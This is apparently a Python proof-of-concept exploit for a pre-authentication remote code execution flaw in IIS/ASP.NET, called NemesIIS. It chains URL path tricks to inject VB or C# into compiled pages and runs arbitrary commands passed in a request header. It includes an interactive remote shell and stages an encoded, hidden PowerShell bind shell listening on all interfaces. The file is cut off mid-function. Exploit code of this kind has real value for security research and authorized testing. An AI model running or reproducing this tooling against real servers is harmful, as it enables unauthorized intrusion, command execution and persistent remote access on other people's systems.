#!/usr/bin/env python3
"""NemesIIS (CVE-2026-142748) pre-authentication RCE proof of concept.

Independent implementation for authorized redteaming and shiiiiiii. Standard library only.

Chains the three NemesIIS gadgets:
  A. legacy `...` path normalization (httpRuntime targetFramework < 4.6.2)
  B. cookieless `/(X(A))/` rewrite with a stale savedQuery pointer that
     smuggles `\\..` and a colon into PathInfo past HTTP.sys validation
  C. unescaped file name in the VB `#ExternalSource("...")` pragma
  D. Shout out BlkPh0x.

Stage 1 probes the WinSxS `aspnet_webadmin` corpus with a benign marker payload
(only sets a response header) to confirm code execution and identify the
component. Stage 2 sends the command payload and returns stdout.

The command travels in the `X-Cmd` request header, so it is not bound by the
HTTP.sys URL segment limit and may contain slashes, pipes and quotes.

C# lab mode (`--mode csharp-lab`) is a separate experiment. It was
observed on an isolated, unpatched Windows 26100.9974 IIS guest with a deliberately
modified root web.config: allowDoubleEscaping=true, urlLinePragmas=true,
compilation debug=false, and ScriptModule-4.0 removed. The mode does not change
server configuration. By default it writes a numeric marker through injected C#.
With an explicit --command, it launches a short cmd.exe command from the injected
C# and returns stdout bounded by start/end markers.
It is a variant of the disclosed CVE, not evidence of a patched-build bypass.

The default C# page target is the Windows-installed .NET Framework x64
Config/DefaultWsdlHelpGenerator.aspx (`--csharp-page wsdl64`). Use `wsdl32`
for the x86 copy, or provide a drive-root-relative physical page path.
Use `--csharp-page auto` to probe the known Framework locations and version
directories with harmless candidate/missing-file controls. The HTTP pattern
selects a plausible C# target; it cannot prove compilation remotely.
On the stock lab configuration this system page reached C# compilation but
failed CS1560; quote-bearing markers were blocked before execution. The
earlier successful C# command result used an explicitly supplied lab fixture.
"""

import argparse
import base64
import datetime as dt
import hashlib
import json
import os
from pathlib import Path
import re
import secrets
import socket
import ssl
import string
import sys
import time
from urllib.parse import quote, urlsplit

LS = chr(0x2028)   # U+2028 LINE SEPARATOR: a VB line break, legal in a file name
LQ = chr(0x201C)   # U+201C / U+201D: VB string delimiters, legal in file names
RQ = chr(0x201D)


class ParseError(Exception):
    """Raised when an HTTP response cannot be parsed."""


# x86 first: the x86 WinSxS component exists on x64 Windows too, and the target
# is a data file, so app-pool bitness does not matter for the path.
CORPUS = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]

CSHARP_KNOWN_PAGES = {
    "wsdl64": "/Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
    "wsdl32": "/Windows/Microsoft.NET/Framework/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
}
CSHARP_AUTO_VERSIONS = ("v4.0.30319", "v2.0.50727", "v1.1.4322")

BANNER_ART = r"""
              ____
            /      \
         /  (O)  (O)  \
        |              |
       |    \      /    |
        \    |\__/|    /
 ____    \ \  \__/  / /
/---\\__  / \ ____ / \
     \ \|  /      \  |/ /
      \ \_|        |_/ /
      | \_|        |_/ |
     |    |        |    |
    |     |        |     |
    |      \      /      |
""".strip("\n").splitlines()

BANNER_FONT = {
    "N": [" _   _ ", "| \\ | |", "|  \\| |", "| |\\  |", "|_| \\_|"],
    "E": [" _____ ", "|  ___|", "| |__  ", "|  __| ", "|_____|"],
    "M": [" __  __ ", "|  \\/  |", "| |\\/| |", "| |  | |", "|_|  |_|"],
    "S": [" ____  ", "/ ___| ", "\\___ \\ ", " ___) |", "|____/ "],
    "I": [" ___ ", "|_ _|", " | | ", " | | ", "|___|"],
    "L": [" _     ", "| |    ", "| |    ", "| |___ ", "|_____|"],
    "O": ["  ___  ", " / _ \\ ", "| | | |", "| |_| |", " \\___/ "],
    "V": ["__     __", "\\ \\   / /", " \\ \\ / / ", "  \\ V /  ", "   \\_/   "],
    "Y": ["__   __", "\\ \\ / /", " \\ V / ", "  | |  ", "  |_|  "],
    "U": [" _   _ ", "| | | |", "| | | |", "| |_| |", " \\___/ "],
    " ": ["   ", "   ", "   ", "   ", "   "],
}


def banner_word(text):
    rows = [""] * 5
    for char in text:
        glyph = BANNER_FONT[char]
        for index in range(5):
            rows[index] += glyph[index] + " "
    return rows


def _use_color(no_color):
    if no_color:
        return False
    if os.environ.get("NO_COLOR") is not None:
        return False
    force = os.environ.get("FORCE_COLOR")
    if force is not None:
        return force != "0"
    return sys.stderr.isatty()


def print_banner(no_color=False):
    top = banner_word("NEMESIIS")
    bottom = banner_word("LOVES YOU")
    left_width = max(len(line) for line in BANNER_ART) + 4
    use_color = _use_color(no_color)
    cyan, magenta, pink, reset = ("\033[96m", "\033[95m", "\033[91m", "\033[0m") if use_color else ("", "", "", "")
    for row in range(max(len(BANNER_ART), 12)):
        left = BANNER_ART[row] if row < len(BANNER_ART) else ""
        right = ""
        color = ""
        if 0 <= row < 5:
            right, color = top[row], magenta
        elif 7 <= row < 12:
            right, color = bottom[row - 7], pink
        sys.stderr.write(cyan + left.ljust(left_width) + reset + color + right + reset + "\n")


LOG_COLOR = False


def log(message):
    if LOG_COLOR:
        for prefix, color in (("[+]", "\033[92m"), ("[-]", "\033[91m"),
                              ("[*]", "\033[96m"), ("[!]", "\033[93m"),
                              ("[i]", "\033[93m")):
            if message.startswith(prefix):
                message = color + prefix + "\033[0m" + message[len(prefix):]
                break
    sys.stderr.write(message + "\n")


def vb_payload(mode, nonce="", command=""):
    body = [":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
    if mode == "probe":
        body += [
            "Dim r=HttpContext.Current.Response",
            "r.Headers(" + LQ + "X-Nemesiis" + RQ + ")=" + LQ + nonce + RQ,
            "r.Flush",
            "r.End",
        ]
    elif mode == "header":
        body += [
            "Dim h=HttpContext.Current",
            "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(h.Request.Headers(" + LQ + "X-Cmd" + RQ + "))",
            "h.Response.Write(o.StdOut.ReadAll()):h.Response.End",
        ]
    elif mode == "inline":
        if any(ch in command for ch in (LQ, RQ, '"')):
            raise ValueError("inline commands may not contain quote characters; use header mode")
        body += [
            "Dim r=HttpContext.Current.Response",
            "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + LQ + command + RQ + ")",
            "r.Write(o.StdOut.ReadAll()):r.End",
        ]
    elif mode == "stage":
        body += [
            "Dim h=HttpContext.Current",
            "CreateObject(" + LQ + "WScript.Shell" + RQ + ").Run(h.Request.Headers(" + LQ + "X-Cmd" + RQ + "),0,False)",
            "h.Response.Write(" + LQ + "OK" + RQ + "):h.Response.End",
        ]
    else:
        raise SystemExit("unknown payload mode " + mode)
    body += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"]
    return LS.join(body)


URL_SPECIAL = set("?%&=+;# ")


def encode_segment(text):
    out = []
    for ch in text:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch in URL_SPECIAL:
            out.append("".join("%%%02X" % b for b in ch.encode("utf-8")))
        elif 33 <= ord(ch) < 127 and ch != "/":
            out.append(ch)
        else:
            out.append("".join("%%%02X" % b for b in ch.encode("utf-8")))
    return "".join(out)


def carrier_path(base_path, segment, winsxs, depth):
    traversal = "/..." * depth
    parents = "\\.." * (depth + 6)
    # The pad must be as long as the smuggled parent chain (3 chars each) so the
    # path info normalises back to the file; scale it with depth.
    pad = "s" * ((depth + 6) * 3)
    return (
        base_path + "/(X(A))/" + segment + traversal
        + "/Windows/WinSxS/" + winsxs + "/default.aspx/" + pad
        + "/..?" + parents + "?x"
    )


def csharp_lab_segment(marker, command_mode=False):
    """Close the URL #line filename, inject C#, and consume its tail."""
    if command_mode:
        source = (
            'Response.Write(System.Diagnostics.Process.Start('
            'new System.Diagnostics.ProcessStartInfo("cmd",Request.Headers["X-Cmd"])'
            '{RedirectStandardOutput=true,UseShellExecute=false})'
            '.StandardOutput.ReadToEnd());Response.End();'
        )
        encoded = quote(source, safe="().=,").replace("%22", "%2522")
        return (":CSCMD" + token(4) + "%2522%E2%80%A8" + encoded
                + "%E2%80%A8%23warning%20x")
    return (
        ":CSRUN" + token(8) + "%2522%E2%80%A8"
        + "Response.Write(" + str(marker) + ")%3BResponse.End()%3B"
        + "%E2%80%A8%23warning%20CS_RUN_MARKER"
    )


def csharp_parent_count(page_path, depth):
    # Map the drive-root-relative page back to a real file:
    #   * depth      - the leading /.../ chain that escapes the web root
    #   * len(parts) - one component per directory, plus the file name
    # The +2 is an empirical constant, not a derivation: it is what mapped
    # for the lab fixture page and both system WSDL pages. The drive letter
    # is not in the URL, and one config-parent hop is folded into the
    # constant. Revisit it when the WinSxS / Framework layout changes.
    return depth + len(page_path.strip("/").split("/")) + 2


def csharp_lab_path(base_path, segment, page_path, depth):
    parent_count = csharp_parent_count(page_path, depth)
    parents = "\\.." * parent_count
    pad = "s" * (parent_count * 3)
    return (base_path + "/(X(A))/" + segment + "/..." * depth
            + page_path + "/" + pad + "/..?" + parents + "?x")


def csharp_auto_pages():
    for version in CSHARP_AUTO_VERSIONS:
        for arch in ("Framework64", "Framework"):
            name = "wsdl" + ("64" if arch == "Framework64" else "32") + "-" + version
            page = ("/Windows/Microsoft.NET/" + arch + "/" + version
                    + "/Config/DefaultWsdlHelpGenerator.aspx")
            yield name, page


def discover_csharp_page(scheme, host, port, host_header, base_path, timeout, verify):
    """Select a plausible Windows C# file using a missing-file control.

    A remote HTTP 500/404 differential is only a mapping signal. The lab's
    localhost diagnostics established CS1560 for its installed v4 copies.
    """
    rows = []
    for name, page in csharp_auto_pages():
        marker = token(8)
        segment = ":CSFIND" + marker
        control = page[:-5] + "Missing" + marker + ".aspx"
        row = {"name": name, "page": page, "control_page": control,
               "depth": 8, "parents": csharp_parent_count(page, 8), "probes": []}
        for kind, path_page in (("candidate", page), ("missing-control", control)):
            path = csharp_lab_path(base_path, segment, path_page, 8)
            captured = []
            probe = {"kind": kind, "path": path}
            try:
                response = send_request(scheme, host, port, host_header, path, [],
                                        timeout, verify, request_sink=captured)
            except OSError as error:
                response = None
                probe["error"] = "%s: %s" % (type(error).__name__, error)
            if captured:
                probe["_request"] = captured[0]
            if response is not None:
                probe["_response"] = response
                probe["status"] = parse_response(response)[0]
            row["probes"].append(probe)
        first, second = row["probes"]
        row["plausible"] = (first.get("status") == 500 and second.get("status") == 404)
        rows.append(row)
        log("[discover] %s candidate=%s missing-control=%s plausible=%s" %
            (name, first.get("status"), second.get("status"), row["plausible"]))
        if row["plausible"]:
            return page, rows
    return None, rows


def save_csharp_discovery(evidence_dir, rows):
    """Write exact discovery traffic and return JSON-safe metadata."""
    saved = []
    for index, row in enumerate(rows, 1):
        item = {key: value for key, value in row.items() if key != "probes"}
        item["probes"] = []
        for probe in row["probes"]:
            entry = {key: value for key, value in probe.items() if not key.startswith("_")}
            for direction in ("request", "response"):
                data = probe.get("_" + direction)
                if data is None:
                    continue
                entry[direction + "_bytes"] = len(data)
                entry[direction + "_sha256"] = hashlib.sha256(data).hexdigest()
                if evidence_dir is not None:
                    filename = "discovery-%02d-%s-%s.bin" % (index, probe["kind"], direction)
                    (evidence_dir / filename).write_bytes(data)
                    entry[direction + "_file"] = filename
            item["probes"].append(entry)
        saved.append(item)
    return saved


def parse_target(target):
    if "://" not in target:
        target = "http://" + target
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    if parts.username or parts.password:
        raise SystemExit("URL userinfo is not supported")
    port = parts.port or (443 if parts.scheme == "https" else 80)
    base_path = parts.path.rstrip("/")
    host_header = parts.netloc
    return parts.scheme, parts.hostname, port, host_header, base_path


def dechunk(body):
    out = bytearray()
    rest = body
    while rest:
        line, sep, rest = rest.partition(b"\r\n")
        if not sep:
            break
        try:
            size = int(line.split(b";", 1)[0].strip(), 16)
        except ValueError:
            raise ParseError("invalid chunk size line: %r" % line[:32])
        if size == 0:
            break
        if len(rest) < size + 2:
            raise ParseError("truncated chunk body")
        out += rest[:size]
        rest = rest[size + 2:]
    return bytes(out)


def send_request(scheme, host, port, host_header, path, extra_headers, timeout, verify,
                 request_sink=None):
    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + host_header,
        "User-Agent: Mozilla/5.0 (compatible; NemesIIS-PoC)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    lines += extra_headers
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")
    if request_sink is not None:
        request_sink.append(request)

    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        sock.settimeout(timeout)
        if scheme == "https":
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if verify:
                context.load_default_certs()
            else:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.sendall(request)
        return _read_response(sock)
    finally:
        sock.close()


def _read_response(sock):
    """Read an HTTP response, stopping once the body is provably complete.

    Prevents blocking for the full socket timeout when a proxy or WAF ignores
    ``Connection: close`` and keeps the connection alive.
    """
    chunks = []
    header_end = -1
    expected = None          # None = unknown, -1 = chunked, >=0 = content-length
    while True:
        try:
            chunk = sock.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        chunks.append(chunk)
        data = b"".join(chunks)
        if header_end < 0:
            header_end = data.find(b"\r\n\r\n")
            if header_end >= 0:
                blob = data[:header_end].lower()
                if b"transfer-encoding:" in blob and b"chunked" in blob:
                    expected = -1
                else:
                    for line in blob.split(b"\r\n"):
                        if line.startswith(b"content-length:"):
                            try:
                                expected = int(line.split(b":", 1)[1].strip())
                            except ValueError:
                                expected = None
                            break
        if header_end >= 0:
            body = data[header_end + 4:]
            if expected is not None and expected >= 0 and len(body) >= expected:
                break
            if expected == -1 and body.endswith(b"\r\n0\r\n\r\n"):
                break
    return b"".join(chunks)


def parse_response(data):
    head, _, body = data.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    status = 0
    if lines and len(lines[0].split()) >= 2:
        try:
            status = int(lines[0].split()[1])
        except ValueError:
            pass
    headers = {}
    for line in lines[1:]:
        key, sep, value = line.partition(b":")
        if sep:
            headers[key.strip().lower().decode("latin-1")] = value.strip().decode("latin-1")
    if "chunked" in headers.get("transfer-encoding", "").lower():
        try:
            body = dechunk(body)
        except ParseError as error:
            log("[!] malformed chunked response: %s" % error)
            body = b""
    elif "content-length" in headers:
        try:
            body = body[:int(headers["content-length"])]
        except ValueError:
            pass
    return status, headers, body


def decode_output(body):
    try:
        text = body.decode("utf-8")
        if "\ufffd" in text:
            text = body.decode("latin-1")
    except UnicodeDecodeError:
        text = body.decode("latin-1")
    return text.replace("\r\n", "\n")


def token(length):
    alphabet = string.ascii_letters
    return "".join(secrets.choice(alphabet) for _ in range(length))


def nonce():
    return secrets.token_hex(4)          # 8 hex chars, same as before


def run_once(args, scheme, host, port, host_header, base_path, winsxs, depth, command):
    """Execute one command through a fresh compilation; returns (status, text)."""
    status = 0
    for _try in range(3):
        uniq = token(8)
        payload = vb_payload("header", command=command)
        segment = encode_segment(uniq + payload)
        path = carrier_path(base_path, segment, winsxs, depth)
        data = send_request(scheme, host, port, host_header, path,
                            ["X-Cmd: " + command], args.timeout, args.verify)
        status, headers, body = parse_response(data)
        if status == 200 or body:
            return status, decode_output(body)
    return status, ""


def interactive_shell(args, scheme, host, port, host_header, base_path, winsxs, depth):
    """Request-per-command interactive shell with client-side cwd tracking."""
    log("[*] shell ready: %s depth %d (each command compiles a fresh page)" % (winsxs, depth))
    status, out = run_once(args, scheme, host, port, host_header, base_path, winsxs, depth, "cmd /c cd")
    cwd = out.strip().splitlines()[-1].strip() if out.strip() else "C:\\"
    if not re.match(r"^[A-Za-z]:\\", cwd):
        cwd = "C:\\"

    is_tty = sys.stdin.isatty()
    use_color = is_tty and not args.no_color and os.environ.get("NO_COLOR") is None
    cyan, reset = ("\033[96m", "\033[0m") if use_color else ("", "")
    history = []

    while True:
        prompt = (cyan + "nemesiis " + cwd + "> " + reset) if is_tty else ""
        try:
            line = input(prompt)
        except EOFError:
            break
        except KeyboardInterrupt:
            print()
            break
        line = line.strip()
        if not line:
            continue
        if line.lower() in ("exit", "quit"):
            break
        if line.lower() in ("cls", "clear"):
            sys.stdout.write("\033[2J\033[H" if is_tty else "\n" * 50)
            sys.stdout.flush()
            continue
        if line.lower() == "history":
            for index, item in enumerate(history, 1):
                print("%4d  %s" % (index, item))
            continue
        if line.lower() == "sysinfo":
            line = 'whoami & hostname & ver & ipconfig | findstr /i "IPv4"'
        if line.lower() in ("help", "?"):
            print("commands: cd <dir>, pwd, cls, sysinfo, history, exit. Anything else runs via cmd.exe.")
            print("Each command is a fresh HTTP request; stderr is not captured unless you add 2>&1.")
            print("tip: --shell --persistent gives a stateful, instant shell (PowerShell bind stage).")
            continue
        history.append(line)
        if line.lower() == "pwd":
            print(cwd)
            continue

        if line.lower() == "cd" or line.lower().startswith("cd "):
            target = line[3:].strip().strip('"')
            if not target:
                print(cwd)
                continue
            status, out = run_once(args, scheme, host, port, host_header, base_path,
                                   winsxs, depth, 'cmd /c cd /d "%s" 2>&1 & cd' % target)
            lines = [item.strip() for item in out.splitlines() if item.strip()]
            new_cwd = lines[-1] if lines else cwd
            if re.match(r"^[A-Za-z]:\\", new_cwd) and new_cwd.lower() != cwd.lower():
                cwd = new_cwd
            elif new_cwd.lower() == cwd.lower():
                text = out.strip()
                if text and text.lower() != cwd.lower():
                    print(text)
            else:
                print(out.rstrip())
            continue

        marker = "NEMESIIS-CWD-" + nonce()
        cmdline = 'cmd /c cd /d "%s" & %s & echo %s & cd' % (cwd, line, marker)
        try:
            status, out = run_once(args, scheme, host, port, host_header, base_path,
                                   winsxs, depth, cmdline)
        except OSError as error:
            log("[!] %s" % error)
            continue
        if marker in out:
            before, _, after = out.partition(marker)
            body = before.rstrip("\r\n")
            if body.strip():
                print(body)
            tail = [item.strip() for item in after.splitlines() if item.strip()]
            if tail:
                cwd = tail[0]
        else:
            text = out.strip()
            if "Server Error in" in text or text[:80].lstrip().startswith("<!DOCTYPE html>"):
                log("[!] HTTP %d: ASP.NET error page (use --full/debug on the server to see it)" % status)
            elif text:
                print(text)
            log("[!] no cwd marker in the response (status %d)" % status)
    log("[*] shell closed")
    return 0


BIND_SCRIPT = r"""
$ErrorActionPreference='SilentlyContinue'
$l=[Net.Sockets.TcpListener]::new([Net.IPAddress]::Any,__PORT__)
$l.Start()
$end=(Get-Date).AddMinutes(60)
while($true){
  if((Get-Date) -gt $end){ $l.Stop(); return }
  if(-not $l.Pending()){ Start-Sleep -Milliseconds 500; continue }
  $c=$l.AcceptTcpClient()
  $s=$c.GetStream()
  $r=[IO.StreamReader]::new($s)
  $w=[IO.StreamWriter]::new($s)
  $w.AutoFlush=$true
  $p=[Diagnostics.Process]::new()
  $p.StartInfo.FileName='cmd.exe'
  $p.StartInfo.Arguments='/q /k'
  $p.StartInfo.UseShellExecute=$false
  $p.StartInfo.RedirectStandardInput=$true
  $p.StartInfo.RedirectStandardOutput=$true
  $p.StartInfo.RedirectStandardError=$true
  $p.StartInfo.CreateNoWindow=$true
  $p.Start()
  $p.StandardInput.WriteLine('@echo off')
  $p.StandardInput.WriteLine('prompt __NM_PROMPT__')
  while(($line=$r.ReadLine()) -ne $null){
    if($line -eq '__NM_QUIT__'){ $p.Kill(); $c.Close(); return }
    if((Get-Date) -gt $end){ $p.Kill(); $c.Close(); return }
    $p.StandardInput.WriteLine($line)
    $out=''
    while($true){
      $o=$p.StandardOutput.ReadLine()
      if($o -eq $null){ break }
      if($o -match '^__NM_[0-9a-f]{32}__$'){ break }
      if($o -eq '__NM_PROMPT__'){ continue }
      $out += $o + "`n"
    }
    $w.Write($out)
    $w.WriteLine('__NM_DONE__')
  }
  $p.Kill()
  $c.Close()
}
"""


def stage_persistent(args, scheme, host, port, host_header, base_path, winsxs, depth, bind_port):
    """Launch the PowerShell bind shell once, then connect to it."""
    script = BIND_SCRIPT.replace("__PORT__", str(bind_port))
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    command = "powershell -NoProfile -WindowStyle Hidden -EncodedCommand " + encoded
    payload = vb_payload("stage")
    segment = encode_segment(token(8) + payload)
    path = carrier_path(base_path, segment, winsxs, depth)
    try:
        data = send_request(scheme, host, port, host_header, path,
                            ["X-Cmd: " + command], args.timeout, args.verify)
    except OSError as error:
        log("[!] staging request failed: %s" % error)
        return None
    status, headers, body = parse_response(data)
    if status != 200 or b"OK" not in body:
        log("[!] staging failed (status %d)" % status)
        return None
    log("[*] stage sent, waiting for the listener on %s:%d" % (host, bind_port))
    deadline = time.time() + 12
    while time.time() < deadline:
        try:
            return socket.create_connection((host, bind_port), timeout=2)
        except OSError:
            time.sleep(0.5)
    log("[!] no listener accepted on %s:%d (firewall or PowerShell blocked)" % (host, bind_port))
    return None


def persistent_shell(args, sock, host, bind_port):
    """Stateful cmd.exe over the staged TCP channel: instant, env/cwd persist."""
    buffer = b""

    def read_line():
        nonlocal buffer
        while b"\n" not in buffer:
            chunk = sock.recv(65536)
            if not chunk:
                return None
            buffer += chunk
        line, _, buffer = buffer.partition(b"\n")
        return line.rstrip(b"\r").decode("utf-8", "replace")

    def run(line):
        marker = "__NM_" + secrets.token_hex(16) + "__"     # 32 hex chars
        sock.sendall((line + " 2>&1 & cd & echo " + marker + "\r\n").encode("utf-8"))
        collected = []
        while True:
            item = read_line()
            if item is None:
                raise OSError("connection closed by the target")
            if item == "__NM_DONE__":
                break
            if item == "__NM_PROMPT__":
                continue
            collected.append(item)
        text = "\n".join(collected).rstrip("\n")
        lines = text.splitlines()
        cwd = None
        if lines and re.match(r"^[A-Za-z]:\\", lines[-1].strip()):
            cwd = lines[-1].strip()
            lines = lines[:-1]
        return "\n".join(lines).rstrip("\n"), cwd

    log("[*] persistent shell %s:%d (stateful cmd.exe, no recompilation)" % (host, bind_port))
    try:
        run("echo __NM_INIT__")          # discard the initial banner/prompt
        _, cwd = run("cd")
    except OSError as error:
        log("[!] handshake failed: %s" % error)
        sock.close()
        return 1
    cwd = cwd or "?"

    is_tty = sys.stdin.isatty()
    use_color = is_tty and not args.no_color and os.environ.get("NO_COLOR") is None
    cyan, reset = ("\033[96m", "\033[0m") if use_color else ("", "")
    history = []

    while True:
        prompt = (cyan + "nemesiis " + cwd + "> " + reset) if is_tty else ""
        try:
            line = input(prompt)
        except EOFError:
            break
        except KeyboardInterrupt:
            print()
            break
        line = line.strip()
        if not line:
            continue
        if line.lower() in ("exit", "quit"):
            try:
                sock.sendall(b"__NM_QUIT__" + bytes([13, 10]))
            except OSError:
                pass
            break
        if line.lower() in ("detach", "background"):
            log("[*] detached; the listener stays up on %s:%d" % (host, bind_port))
            sock.close()
            return 0
        if line.lower() in ("cls", "clear"):
            sys.stdout.write("\033[2J\033[H" if is_tty else "\n" * 50)
            sys.stdout.flush()
            continue
        if line.lower() == "history":
            for index, item in enumerate(history, 1):
                print("%4d  %s" % (index, item))
            continue
        if line.lower() == "sysinfo":
            line = 'whoami & hostname & ver & ipconfig | findstr /i "IPv4"'
        if line.lower() in ("help", "?"):
            print("persistent shell: stateful cmd.exe. cd/env persist. Commands:")
            print("  exit      close the session and stop the listener")
            print("  detach    close the client, leave the listener running")
            print("  sysinfo   user/host/OS/IPv4 summary")
            print("  history   this session's commands")
            print("  pwd/cls   client-side; anything else runs in cmd.exe")
            continue
        history.append(line)
        if line.lower() == "pwd":
            print(cwd)
            continue
        try:
            out, new_cwd = run(line)
        except OSError as error:
            log("[!] %s" % error)
            sock.close()
            return 1
        if out.strip():
            print(out)
        if new_cwd:
            cwd = new_cwd
    try:
        sock.close()
    except OSError:
        pass
    log("[*] shell closed")
    return 0


def run_csharp_lab(args, scheme, host, port, host_header, base_path):
    """Verify the conditional C# marker or short command path in the lab."""
    page_selector = "auto" if args.csharp_discover_only else (args.csharp_page or "wsdl64")
    page = (None if page_selector.lower() == "auto" else
            CSHARP_KNOWN_PAGES.get(page_selector.lower(), page_selector))
    if base_path:
        log("[-] C# lab mode was validated only with a site-root --target URL")
        return 2
    if page is not None:
        if not re.fullmatch(r"/[A-Za-z0-9._/-]+\.aspx", page, re.I):
            log("[-] supply --csharp-page as auto, wsdl64, wsdl32, or /path/from/drive/root/page.aspx")
            return 2
        if any(part in ("", ".", "..", "...") for part in page.split("/")[1:]):
            log("[-] --csharp-page must not contain empty or traversal segments")
            return 2
    marker = args.csharp_marker
    if marker is None:
